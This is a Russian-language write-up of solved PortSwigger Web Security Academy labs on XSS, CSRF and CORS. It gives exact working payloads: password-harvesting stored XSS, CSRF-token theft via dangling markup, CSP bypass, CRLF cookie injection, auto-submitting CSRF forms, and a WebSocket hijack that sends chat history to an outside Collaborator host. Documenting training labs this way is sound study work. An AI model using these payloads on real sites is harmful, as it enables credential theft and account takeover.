- **Статус:** Решена в `report2` (и `report1`) - `Solved` (без Burp Collaborator, через публикацию комментария на том же домене).
- **Суть уязвимости и цель:** Хранимая XSS в комментариях блога; при просмотре поста менеджер паролей браузера жертвы автоматически подставляет сохраненные логин и пароль, если на странице присутствуют поля `username` и `password`. Цель - перехватить учетные данные и войти в аккаунт жертвы.
- **Решение и точный Payload:**
  1. Точка входа: поле `comment` формы `POST /post/comment` на посте `postId=5`.
  2. Поскольку на момент прохождения (2026-11-13) у автора не было Burp Collaborator (`ag_76a7cc57` `[757]`), применено альтернативное решение без внешнего сервера (`part_2.md` `[359]`-`[361]`): скрипт ждет события `change` на внедренном поле пароля, берет `csrf` со страницы и публикует новый комментарий с логином и паролем жертвы:
     ```html
     <input type="text" id="username" name="username" />
     <input type="password" id="password" name="password" />
     <script>
     document.getElementById("password").addEventListener("change", async function () {
         const username = document.getElementById("username").value;
         const password = this.value;
         const str = `username: ${username} password: ${password}`;
         const csrf_token = document.querySelector('input[name="csrf"]').value;

         await fetch("/post/comment", {
             method: "POST",
             headers: {
                 "Content-Type": "application/x-www-form-urlencoded"
             },
             body: `csrf=${csrf_token}&postId=5&comment=${encodeURIComponent(str)}&name=sdasd&email=fdf%40ca.com&website=https%3A%2F%2Fdsfl343klfdsf4wl.net`
         });
     });
     </script>
     ```
  3. После обновления страницы блога учетные данные администратора прочитаны из опубликованного комментария и использованы для входа.
  4. Наблюдаемый результат (`report2/image27.png`, `report1/image84.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p55]`, `[p189]`-`[p191]`), `report1` (`[p415]`-`[p417]`), скриншот `report2/image27.png`, чаты `252c7dc1_parts/part_2.md` (`[357]`-`[361]`), [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md).

### 6.28 Использование XSS для обхода защиты от CSRF
- **Официальное название и сложность:** `Exploiting XSS to bypass CSRF defenses` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Смена почты (`POST /my-account/change-email`) защищена одноразовым CSRF-токеном из страницы `/my-account`, но хранимая XSS в комментариях блога выполняется в контексте того же источника (`same-origin`), позволяя прочитать токен и отправить форму от лица просматривающей жертвы. Цель - сменить email жертвы.
- **Решение и точный Payload:**
  1. Точка входа: поле `comment` формы `POST /post/comment` (пост `postId=7` в `ag_76a7cc57`).
  2. Первая попытка с `fetch` и уже занятым адресом `hacked@test.com` не сработала, так как приложение отклоняет дублирующийся email.
  3. Финальный payload (`ag_76a7cc57` `[890]`-`[902]`):
     ```html
     <script>
     var req = new XMLHttpRequest();
     req.onload = handleResponse;
     req.open('get', '/my-account', true);
     req.send();
     function handleResponse() {
         var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
         var changeReq = new XMLHttpRequest();
         changeReq.open('post', '/my-account/change-email', true);
         changeReq.send('csrf=' + token + '&email=pwned777999@test.com');
     };
     </script>
     ```
     (Примечание: в чате `ag_76a7cc57` строка отчета была сгенерирована под временным номером `6.27`, в отчетах `report1` и `report2` корректно идет под `6.28`).
  4. Наблюдаемый результат (`report2/image28.png`, `report1/image85.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p56]`, `[p192]`-`[p194]`), `report1` (`[p418]`-`[p420]`), скриншот `report2/image28.png`, чат [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md) (`[795]`-`[915]`).

### 6.29 Отражённый XSS со строгой CSP и незавершённой разметкой
- **Официальное название и сложность:** `Reflected XSS protected by very strict CSP, with dangling markup attack` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Примечание о расхождении в отчете:** В оглавлении `report2` (`[p57]`) и на скриншоте `report2/image29.png` (`report1/image86.png`) указана именно эта задача (`Reflected XSS protected by very strict CSP, with dangling markup attack`, `LAB Solved`). Однако в основном тексте `report1` (`[p424]`) и `report2` (`[p198]`) под номером `6.29` ошибочно вставлена точная копия абзаца от `6.27` (про перехват паролей). Реальный ход решения зафиксирован в `252c7dc1_parts/part_2.md` (`[362]`-`[363]`).
- **Суть уязвимости и цель:** Строгая CSP запрещает выполнение скриптов и загрузку подресурсов со сторонних доменов, но не ограничивает тег `<base>` (директива `base-uri` не закрыта). Параметр `email` на странице `/my-account` отражается без экранирования. При внедрении ссылки с текстом `Click` и незакрытого тега `<base target="` последующая HTML-разметка страницы до следующей кавычки (включая скрытый `csrf`-токен) попадает в `window.name` при клике. Цель - похитить CSRF-токен жертвы и сменить ее почту на `hacker@evil-user.net`.
- **Решение и точный Payload (`part_2.md` `[363]`):**
  1. Шаг 1 - кража CSRF-токена (Exploit Server, `Body`):
     ```html
     <script>
     if(window.name) {
         new Image().src='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?token='+encodeURIComponent(window.name);
     } else {
         location = 'https://YOUR-LAB-ID.web-security-academy.net/my-account?email="><a href="https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit">Click</a><base target="';
     }
     </script>
     ```
     После `Store` и `Deliver exploit to victim` значение `csrf` извлечено из `Access log` (`/log?token=...`).
  2. Шаг 2 - смена почты жертвы (Exploit Server, `Body`):
     ```html
     <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
     <input type="hidden" name="email" value="hacker@evil-user.net">
     <input type="hidden" name="csrf" value="STOLEN_CSRF_TOKEN">
     </form>
     <script>
     document.forms[0].submit();
     </script>
     ```
  3. Наблюдаемый результат (`report2/image29.png`, `report1/image86.png`): баннер `LAB Solved`.
- **Источники:** `report2` (`[p57]`, `[p196]`-`[p198]`), `report1` (`[p422]`-`[p424]`), скриншот `report2/image29.png`, чат `252c7dc1_parts/part_2.md` (`[362]`-`[363]`).

### 6.30 Отражённый XSS с обходом CSP
- **Официальное название и сложность:** `Reflected XSS protected by CSP, with CSP bypass` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** В HTTP-заголовке `Content-Security-Policy` значение URL-параметра `token` подставляется напрямую в директиву `report-uri /csp-report?token=...` без фильтрации точки с запятой `;`. В Chrome директива `script-src-elem` имеет приоритет над `script-src` для элементов `<script>`, что позволяет внедрить `;script-src-elem 'unsafe-inline'` и выполнить отраженный скрипт из `search`. Цель - обойти CSP и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: GET-параметры `search` и `token`.
  2. URL-пейлоад, открытый в Chrome (`part_2.md` `[367]`):
     ```text
     https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cscript%3Ealert(1)%3C/script%3E&token=%3Bscript-src-elem%20%27unsafe-inline%27
     ```
  3. Наблюдаемый результат (`report2/image30.png`, `report1/image87.png`): в Chrome выполнен `alert(1)` и статус в шапке сменился на `LAB Solved`. Итоговый дашборд блока в `report2/image31.png` (`report1/image88.png`) показывает `19/61 Apprentice`, `43/173 Practitioner`, `6/39 Expert` (`24%`).
- **Источники:** `report2` (`[p58]`, `[p200]`-`[p205]`), `report1` (`[p426]`-`[p431]`), скриншоты `report2/image30.png`, `report2/image31.png`, чат `252c7dc1_parts/part_2.md` (`[364]`-`[367]`).

---

## Перекрестные связи с Блоками 7 и 8

В ходе анализа выявлены смежные лабораторные работы из последующих блоков, опирающиеся на техники Блока 6 (XSS и инъекции в браузере):
- **7.5 / 7.6 (CSRF с cookie в подконтрольном параметре):** используют инъекцию перевода строки в параметре поиска для подстановки cookie жертве (подробный разбор в секции Блоков 7-11).
- **7.9 (`SameSite Strict bypass via sibling domain`):** использует отраженный XSS в форме входа на родственном поддомене `cms-...` для перехвата истории чата по WebSocket и отправки данных в Collaborator (закрыта в `report3_paid/image29.png`).
- **8.3 (`CORS vulnerability with trusted insecure protocols`):** использует отраженный XSS в параметре `productId` на незащищенном поддомене `http://stock.<lab-id>.web-security-academy.net/?productId=4<script>...</script>&storeId=1` для чтения `/accountDetails` с `withCredentials=true`. При дорешивании 2026-12-06 (`part_4.md`, [ag_85df8745_lab_8_3_report.md](./exported_chats/ag_85df8745_lab_8_3_report.md), `report3_paid/image32.png`) для обхода принудительного HTTPS-First в Chrome 158 применена связка `window.open` + `Cache-Control: no-store` + перезапись `/exploit` в `302 Found` + `history.back()`.


---

# Документация лабораторных работ: Блоки 7-11 (CSRF, CORS, SSRF, NoSQL Injection, Access Control)

Сводный разбор 38 лабораторных работ по материалам отчетов (`ЮнусовАВ_report2.docx`, `ЮнусовАВ_report3.docx`, `ЮнусовАВ_report3_с_платными.docx`), скриншотов в `scratch/docx_media/`, логов переписок (`252c7dc1`, `ag_85df8745`, `ag_c5746126`, `codex_2026-12-06_*`) и локальных файлов на рабочем столе (`Python Script.py`, `1.txt`).

Ключевые особенности и сверка по блокам 7-11:
- **Платная зона (`report3` / `report3_paid`)**: задания `7.9`, `9.6`, `9.7` были пропущены с пометкой «Платно» из-за необходимости Burp Collaborator (Burp Pro) и дорешаны 05-06.12.2026 после покупки лицензии. В основном разделе `report2` и `report3` пункты `9.6` и `9.7` сохранили старые пометки «Платно», а полные описания и скриншоты вынесены в раздел платных лабораторных в конце `report3`.
- **Расхождение по 8.3**: в `ЮнусовАВ_report2.docx` уже присутствовали текст для `8.3` (`[p260]`) и скриншот `report2/image44.png` (светлая шапка с зеленым статусом `LAB Solved`, прогресс `report2/image45.png`: 22 Apprentice / 53 Practitioner / 6 Expert = 81). При проверке профиля 06.12.2026 (`part_4.md`) задание `8.3` отображалось как `Not solved` на стендах с ботом Chrome 158, где прямой переход на `http://stock...` блокировался режимом HTTPS-First. Итоговое решение с обходом HTTPS-First через `window.open`, перезапись ответа `/exploit` в `302 Found` и `history.back()` выполнено 06-07.12.2026 и занесено в платную зону `report3` (`report3_paid/image32.png`).
- **Примечание по источникам**: в отчетах `report2` и `report3` многие скриншоты обрезаны до заголовка `LAB Solved` без окна Burp Suite или формы Exploit Server. В таких случаях точные URL стендов, куки, токены и скрипты приводятся по логам `part_2.md` - `part_4.md` и локальным файлам, а шаблонные плейсхолдеры (`YOUR-LAB-ID`, `pwned@evil-user.net`, `test@test.com`), оставшиеся из шаблонов в чате при отсутствии конкретных значений в переписке или на скриншотах, отмечены явно.

---

## Блок 7. Межсайтовая подделка запросов (CSRF)

Официальный раздел PortSwigger: `https://portswigger.net/web-security/csrf` (11 лабораторных работ: 1 Apprentice, 10 Practitioner).

### 7.1 CSRF без защитных механизмов
- **Официальное название**: `CSRF vulnerability with no defenses` (`[APPRENTICE]`)
- **URL**: `https://portswigger.net/web-security/csrf/lab-no-defenses`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: функция смены почты принимает `POST`-запрос без анти-CSRF токена и полагается только на автоматическую отправку сессионной cookie браузером (отсутствуют ограничения `SameSite=Strict/Lax`). Цель - изменить email-адрес пользователя с помощью страницы на Exploit Server.
- **Решение и Payload**:
  - Эндпоинт и параметры: `POST /my-account/change-email`, параметр тела `email`.
  - Шаблонный HTML из `part_2.md:1788-1795` (в поле `Body` на Exploit Server):
```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script>
    document.forms[0].submit();
</script>
```
  - Действия: сохранить код (`Store`), нажать `Deliver exploit to victim`. При загрузке страницы браузер жертвы автоматически отправляет форму вместе с сессионной cookie.
  - Наблюдаемый результат: почта изменена, баннер `LAB Solved` на `report2/image32.png`.
  - *Примечание*: в переписке и на скриншоте не сохранен конкретный домен инстанса, в чате использовался шаблон с `YOUR-LAB-ID`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p206-p208]`), `report2/image32.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 1785-1838`).

### 7.2 Проверка CSRF-токена в зависимости от метода запроса
- **Официальное название**: `CSRF where token validation depends on request method` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: сервер проверяет параметр `csrf` только для `POST`-запросов. При смене HTTP-метода на `GET` эндпоинт продолжает обрабатывать смену email без проверки токена.
- **Решение и Payload**:
  - Эндпоинт и параметры: переключение `POST /my-account/change-email` на `GET /my-account/change-email?email=...` (через `Change request method` в Burp Repeater).
  - HTML-шаблон для `Body` Exploit Server (`part_2.md:1869-1876`):
```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="GET">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script>
    document.forms[0].submit();
</script>
```
  - Наблюдаемый результат: после отправки жертве запрос выполняется методом `GET` с сессионной cookie, email меняется, статус `LAB Solved` на `report2/image33.png`.
  - *Примечание*: конкретный домен стенда и скрин Burp в материалах не сохранились; в чате приведена шаблонная форма с `YOUR-LAB-ID`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p210-p212]`), `report2/image33.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 1841-1889`).

### 7.3 Проверка CSRF-токена только при его наличии
- **Официальное название**: `CSRF where token validation depends on token being present` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: сервер отклоняет неверное значение параметра `csrf`, но пропускает проверку целиком, если параметр `csrf` отсутствует в теле `POST`-запроса.
- **Решение и Payload**:
  - Эндпоинт: `POST /my-account/change-email` (только поле `email`, без поля `csrf`).
  - HTML-шаблон для `Body` Exploit Server (`part_2.md:1909-1916`):
```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script>
    document.forms[0].submit();
</script>
```
  - Наблюдаемый результат: при подстановке неверного токена сервер возвращал ошибку, при полном удалении поля `csrf` запрос прошел и изменил почту жертвы. Статус `LAB Solved` на `report2/image34.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p214-p216]`), `report2/image34.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 1891-1929`).

### 7.4 CSRF-токен не привязан к сессии пользователя
- **Официальное название**: `CSRF where token is not tied to user session` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: приложение проверяет наличие валидного неиспользованного CSRF-токена из общего пула, но не сверяет его с текущей сессией пользователя. Токен из аккаунта `wiener` срабатывает в сессии жертвы.
- **Решение и Payload**:
  - Наблюдаемый домен стенда (`part_2.md:1965, 2074`): `0a9000a1049ef07280451250008b00bc.web-security-academy.net`.
  - Авторизоваться под `wiener:peter`, открыть `/my-account` и извлечь неиспользованный токен из формы смены email (наблюдаемый токен пользователя из `[388]`: `qbrf4UPC7fbO40xmh0kQGY8vQb5TpRlp`).
  - Код для `Body` на Exploit Server (`part_2.md:2073-2081`):
```html
<form action="https://0a9000a1049ef07280451250008b00bc.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
    <input type="hidden" name="csrf" value="qbrf4UPC7fbO40xmh0kQGY8vQb5TpRlp" />
</form>
<script>
    document.forms[0].submit();
</script>
```
  - Наблюдаемый результат: сервер принял токен `wiener` в запросе жертвы, статус `LAB Solved` на `report2/image35.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p218-p220]`), `report2/image35.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 1931-2094`).

### 7.5 CSRF-токен привязан к отдельному cookie
- **Официальное название**: `CSRF where token is tied to non-session cookie` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: сервер проверяет соответствие параметра `csrf` из тела запроса отдельной cookie `csrfKey`, не связанной с `session`. Поисковая строка `/?search=` отражает ввод в заголовке `Set-Cookie: LastSearchTerm=...` без фильтрации CRLF (`%0d%0a`), что позволяет внедрить жертве свою cookie `csrfKey` и отправить форму со связанным токеном `csrf`.
- **Решение и Payload**:
  - Наблюдаемые домены из `part_2.md:2176-2192`: стенд `0aff0021043123db80ef584400310016.web-security-academy.net`, Exploit Server `exploit-0a22003e042123c980db574a018e0044.exploit-server.net`.
  - В перехваченном запросе под `wiener:peter` получено значение `mpXtAiczV5vQyP9TpTkv99mWbGpR390n` (по формату соответствовало `csrfKey`, в `[393]` требовалось подставить парный `csrf` из той же пары; в отчете автор зафиксировал завершение без публикации второго значения токена в чате).
  - Наблюдаемая конструкция из `part_2.md:2186-2192` и `part_3.md:91-97`:
```html
<form method="POST" action="https://0aff0021043123db80ef584400310016.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="pwned-0aff-20261114@evil-user.net">
    <input type="hidden" name="csrf" value="PAIR_CSRF_TOKEN">
</form>

<img src="https://0aff0021043123db80ef584400310016.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=mpXtAiczV5vQyP9TpTkv99mWbGpR390n%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
```
  - Наблюдаемый результат: инъекция в `search` прописывает `csrfKey` с флагом `SameSite=None`, обработчик `onerror` отправляет форму с парным `csrf`. Статус `LAB Solved` на `report2/image36.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p222-p224]`), `report2/image36.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2096-2321`), `scratch/252c7dc1_parts/part_3.md` (`lines 65-105`).

### 7.6 Дублирование CSRF-токена в cookie
- **Официальное название**: `CSRF where token is duplicated in cookie` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: уязвимая схема double-submit cookie - сервер сравнивает только равенство cookie `csrf` и параметра формы `csrf` без проверки на стороне сервера. Через CRLF-инъекцию в `/?search=` можно задать произвольную cookie `csrf`.
- **Решение и Payload**:
  - Нагрузка для Exploit Server (`part_2.md:2357-2362`):
```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
    <input type="hidden" name="csrf" value="fake" />
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
```
  - Наблюдаемый результат: после инъекции `csrf=fake` проверка равенства в форме проходит, почта меняется, статус `LAB Solved` на `report2/image37.png`.
  - *Примечание*: точный домен инстанса в переписке не приводился, сохранен шаблон с `YOUR-LAB-ID`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p226-p228]`), `report2/image37.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2323-2375`).

### 7.7 Обход SameSite Lax через подмену метода
- **Официальное название**: `SameSite Lax bypass via method override` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: браузер Chrome по умолчанию применяет к cookie без явного атрибута режим `SameSite=Lax`, блокируя cookie при кросс-сайтовых `POST`-формах, но отправляя их при навигации верхнего уровня методом `GET`. Фреймворк на бэкенде поддерживает переопределение метода через query-параметр `_method=POST`.
- **Решение и Payload**:
  - Эндпоинт: `GET /my-account/change-email?email=test@test.com&_method=POST`.
  - HTML для Exploit Server (`part_2.md:2419-2421`):
```html
<script>
    document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=test@test.com&_method=POST";
</script>
```
  - Наблюдаемый результат: при навигации `document.location` браузер прикрепляет сессионную cookie (`SameSite=Lax`), а сервер интерпретирует запрос как `POST`. Статус `LAB Solved` на `report2/image38.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p230-p232]`), `report2/image38.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2377-2435`).

### 7.8 Обход SameSite Strict через перенаправление на клиенте
- **Официальное название**: `SameSite Strict bypass via client-side redirect` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: сессионная cookie имеет атрибут `SameSite=Strict`, поэтому внешние переходы не передают cookie. Страница подтверждения комментария `/post/comment/confirmation?postId=...` выполняет клиентский редирект на `'/post/' + postId`, что позволяет через `../` инициировать уже внутренний (same-site) запрос к смене почты с передачей cookie.
- **Решение и Payload**:
  - В переписке (`part_2.md:2619, 2669-2682`) сначала тестировался шаблон с `_method=POST` на `0706592c...`, затем на рабочем стенде `0aa900c203171be380a30269019900b8` выяснилось, что сервер требует параметр `submit=1`.
  - Финальный рабочий вариант для Exploit Server (`part_2.md:2679-2682`):
```html
<script>
    document.location = 'https://0aa900c203171be380a30269019900b8.web-security-academy.net/post/comment/confirmation?postId=../my-account/change-email?email=hacker@exploit-server.net%26submit=1';
</script>
```
  - Наблюдаемый результат: клиентский скрипт на `/post/comment/confirmation` выполняет внутренний переход на `/my-account/change-email?email=...&submit=1`, cookie со `Strict` отправляется. Статус `LAB Solved` на `report2/image39.png`.
  - *Расхождение*: в текстовом описании отчета `[p236]` упоминается параметр `_method`, тогда как в ходе отладки в чате (`[418]`) сработал вариант с `submit=1`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p234-p236]`), `report2/image39.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2438-2500, 2609-2686`).

### 7.9 Лабораторная работа с платным доступом / SameSite Strict и соседний поддомен
- **Официальное название**: `SameSite Strict bypass via sibling domain` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain`
- **Статус**: Пропущена в `report2` с пометкой `7.9 платно` (`[p239]`), дорешана 05.12.2026 в платной зоне `report3` / `report3_paid`.
- **Суть уязвимости и цель**: WebSocket-чат `wss://<lab-id>.web-security-academy.net/chat` не защищен CSRF-токенами и при отправке сообщения `READY` отдает всю историю чата (CSWSH). Cookie сессии защищена `SameSite=Strict`, но родственный поддомен `cms-<lab-id>.web-security-academy.net` (same-site к основному домену) содержит reflected XSS в параметре `username` формы `/login` (при смене метода с `POST` на `GET`). Цель - выгрузить переписку жертвы на Burp Collaborator и войти под пользователем `carlos`.
- **Решение и Payload**:
  - Наблюдаемый стенд (`part_4.md:773-851`): основной домен `0a26004a041e0bc583c6872400eb0099.web-security-academy.net`, соседний поддомен `cms-0a26004a041e0bc583c6872400eb0099.web-security-academy.net`, Burp Collaborator `seay64w28b0yp1xoymu4ncmz3q9hxalz.oastify.com`.
  - Внедряемый JS (после URL-кодирования передается в `username` на `cms-.../login`):
```html
<script>var ws=new WebSocket("wss://0a26004a041e0bc583c6872400eb0099.web-security-academy.net/chat");ws.onopen=function(){ws.send("READY")};ws.onmessage=function(e){fetch("https://seay64w28b0yp1xoymu4ncmz3q9hxalz.oastify.com",{method:"POST",mode:"no-cors",body:e.data})};</script>
```
  - Точный код для `Body` на Exploit Server (`part_4.md:778`):
```html
<script>document.location="https://cms-0a26004a041e0bc583c6872400eb0099.web-security-academy.net/login?username=%3Cscript%3Evar%20ws%3Dnew%20WebSocket%28%22wss%3A%2F%2F0a26004a041e0bc583c6872400eb0099.web-security-academy.net%2Fchat%22%29%3Bws.onopen%3Dfunction%28%29%7Bws.send%28%22READY%22%29%7D%3Bws.onmessage%3Dfunction%28e%29%7Bfetch%28%22https%3A%2F%2Fseay64w28b0yp1xoymu4ncmz3q9hxalz.oastify.com%22%2C%7Bmethod%3A%22POST%22%2Cmode%3A%22no-cors%22%2Cbody%3Ae.data%7D%29%7D%3B%3C%2Fscript%3E&password=x";</script>
```
  - Наблюдаемый результат:
    1. На этапе проверки зафиксирован запрос WebSocket с `Origin: https://cms-0a26004a041e0bc583c6872400eb0099.web-security-academy.net` и передачей Strict-cookie `Cookie: session=vc88SRghuunwTQxD36yS9ITLSxi5TEmG` на `GET /chat`, а также `POST`-запросы с JSON-сообщениями чата на Collaborator.
    2. После доставки жертве из пришедшей переписки с `Hal Pline` получен пароль `carlos`, выполнен вход в аккаунт `carlos` (`report3_paid/image29.png` подтверждает `My Account Your username is: carlos` и `LAB Solved`).
- **Источники**: `ЮнусовАВ_report2.docx` (`[p49, p239]`), `ЮнусовАВ_report3.docx` (`[p176-p178]`), `ЮнусовАВ_report3_с_платными.docx` (`[p60, p185-p187]`), `report3_paid/image29.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2539-2580, 2687-2795`), `scratch/252c7dc1_parts/part_4.md` (`lines 750-905, 1432-1436`).

### 7.10 Проверка Referer в зависимости от наличия заголовка
- **Официальное название**: `CSRF where Referer validation depends on header being present` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-depends-on-header-being-present`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: сервер проверяет домен в заголовке `Referer`, но пропускает запрос, если заголовок `Referer` вообще отсутствует. Метатег `referrer` со значением `no-referrer` подавляет отправку заголовка браузером.
- **Решение и Payload**:
  - Эндпоинт: `POST /my-account/change-email`.
  - Шаблонный HTML для `Body` Exploit Server (`part_2.md:2835-2843`):
```html
<meta name="referrer" content="no-referrer">
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script>
    document.forms[0].submit();
</script>
```
  - Наблюдаемый результат: при удалении `Referer` в Repeater сервер принял запрос; после отправки формы с `<meta name="referrer" content="no-referrer">` почта жертвы изменена. Статус `LAB Solved` на `report2/image40.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p241-p243]`), `report2/image40.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2796-2856`).

### 7.11 Обход некорректной проверки Referer
- **Официальное название**: `CSRF with broken Referer validation` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-broken`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: валидатор заголовка `Referer` проверяет только наличие подстроки с доменом приложения в любом месте заголовка. По умолчанию браузер урезает query-строку из `Referer` при кросс-доменных запросах, но директива `unsafe-url` заставляет передавать полный URL вместе с query-параметрами, заданными через `history.pushState`.
- **Решение и Payload**:
  - Шаблонный HTML для `Body` Exploit Server (`part_2.md:2880-2889`):
```html
<meta name="referrer" content="unsafe-url">
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script>
    history.pushState('', '', '/?YOUR-LAB-ID.web-security-academy.net');
    document.forms[0].submit();
</script>
```
  - Наблюдаемый результат: браузер жертвы отправляет `Referer: https://exploit-.../?YOUR-LAB-ID.web-security-academy.net`, проверка подстроки проходит, email изменен. Статус `LAB Solved` на `report2/image41.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p245-p246]`), `report2/image41.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2857-2902`).

---

## Блок 8. Совместное использование ресурсов (CORS)

Официальный раздел PortSwigger: `https://portswigger.net/web-security/cors` (3 лабораторные работы: 2 Apprentice, 1 Practitioner).

### 8.1 CORS с отражением произвольного Origin
- **Официальное название**: `CORS vulnerability with basic origin reflection` (`[APPRENTICE]`)
- **URL**: `https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack`
- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: эндпоинт `/accountDetails` отражает любой заголовок `Origin` в `Access-Control-Allow-Origin` вместе с `Access-Control-Allow-Credentials: true`, позволяя стороннему сайту читать ответ с API-ключом жертвы.
- **Решение и Payload**:
  - Наблюдаемый URL Exploit Server (`part_2.md:2975`): `https://exploit-0aae00cd042136a780f202cd01560011.exploit-server.net/exploit`.
  - В `part_2.md:2958` указан проверочный заголовок `Origin: https://evil.com` для `/accountDetails`.
  - HTML/JS для `Body` Exploit Server (`part_2.md:2940-2950`):
```html
<script>
    var req = new XMLHttpRequest();
    req.onload = function() {
        fetch('/log?key=' + encodeURIComponent(this.responseText));
    };
    req.open('GET', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true);
    req.withCredentials = true;
    req.send();
</script>
```
  - Наблюдаемый результат: после доставки боту в `Access log` эксплойт-сервера зафиксирован запрос `/log?key=...` с JSON профиля администратора, ключ сдан через `Submit solution`, статус `LAB Solved` на `report2/image42.png`.
  - *Примечание*: в переписке при `0aae...` пользователь сначала написал «не работает» на шаблон с `YOUR-LAB-ID`, после чего самостоятельно подставил домен лабы и сдал задание; точный ID стенда в логе не сохранился.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p248-p250]`), `report2/image42.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2905-2977`).

### 8.2 CORS с доверием к Origin null
- **Официальное название**: `CORS vulnerability with trusted null origin` (`[APPRENTICE]`)
- **URL**: `https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack`
